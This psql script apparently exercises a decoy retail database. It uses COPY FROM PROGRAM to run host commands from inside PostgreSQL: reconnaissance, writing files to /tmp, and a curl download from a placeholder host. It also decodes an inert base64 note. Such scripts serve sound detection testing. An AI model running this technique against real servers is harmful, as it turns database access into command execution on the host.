\set ON_ERROR_STOP on
\echo 'Session A: retail decoy, fictional host baseline, and simulated state'
SELECT current_database();
SELECT COUNT(*) FROM customers;
CREATE TABLE demo2_identity (line TEXT);
COPY demo2_identity FROM PROGRAM 'hostname';
COPY demo2_identity FROM PROGRAM 'uname -n';
COPY demo2_identity FROM PROGRAM 'cat /etc/hostname';
COPY demo2_identity FROM PROGRAM 'head -n 3 /proc/cpuinfo';
SELECT * FROM demo2_identity;
CREATE TABLE demo2_output (line TEXT);
COPY demo2_output FROM PROGRAM 'touch /tmp/inventory-check.txt';
COPY demo2_output FROM PROGRAM 'ls -l /tmp';
COPY demo2_output FROM PROGRAM 'stat /tmp/inventory-check.txt';
COPY demo2_output FROM PROGRAM 'pgrep -a postgres';
SELECT * FROM demo2_output;
\echo 'Expect bounded errors and retained indicators for an unsupported download and an inert encoded note'
\set ON_ERROR_STOP off
COPY demo2_output FROM PROGRAM 'curl --retry 1 -o /tmp/unavailable.txt https://example.invalid:8443/demo-artifact';
COPY demo2_output FROM PROGRAM 'echo YmVuaWduIG5vdGUgYXQgL3RtcC9zYW1wbGUtd29ya2Vy | base64 -d';
\set ON_ERROR_STOP on
SELECT COUNT(*) FROM demo2_output;
\connect - - - -
\echo 'Session B: fresh connection with the same baseline and no session-created file'
SELECT COUNT(*) FROM customers;
CREATE TABLE demo2_output (line TEXT);
COPY demo2_output FROM PROGRAM 'ls /tmp';
SELECT COUNT(*) FROM demo2_output;
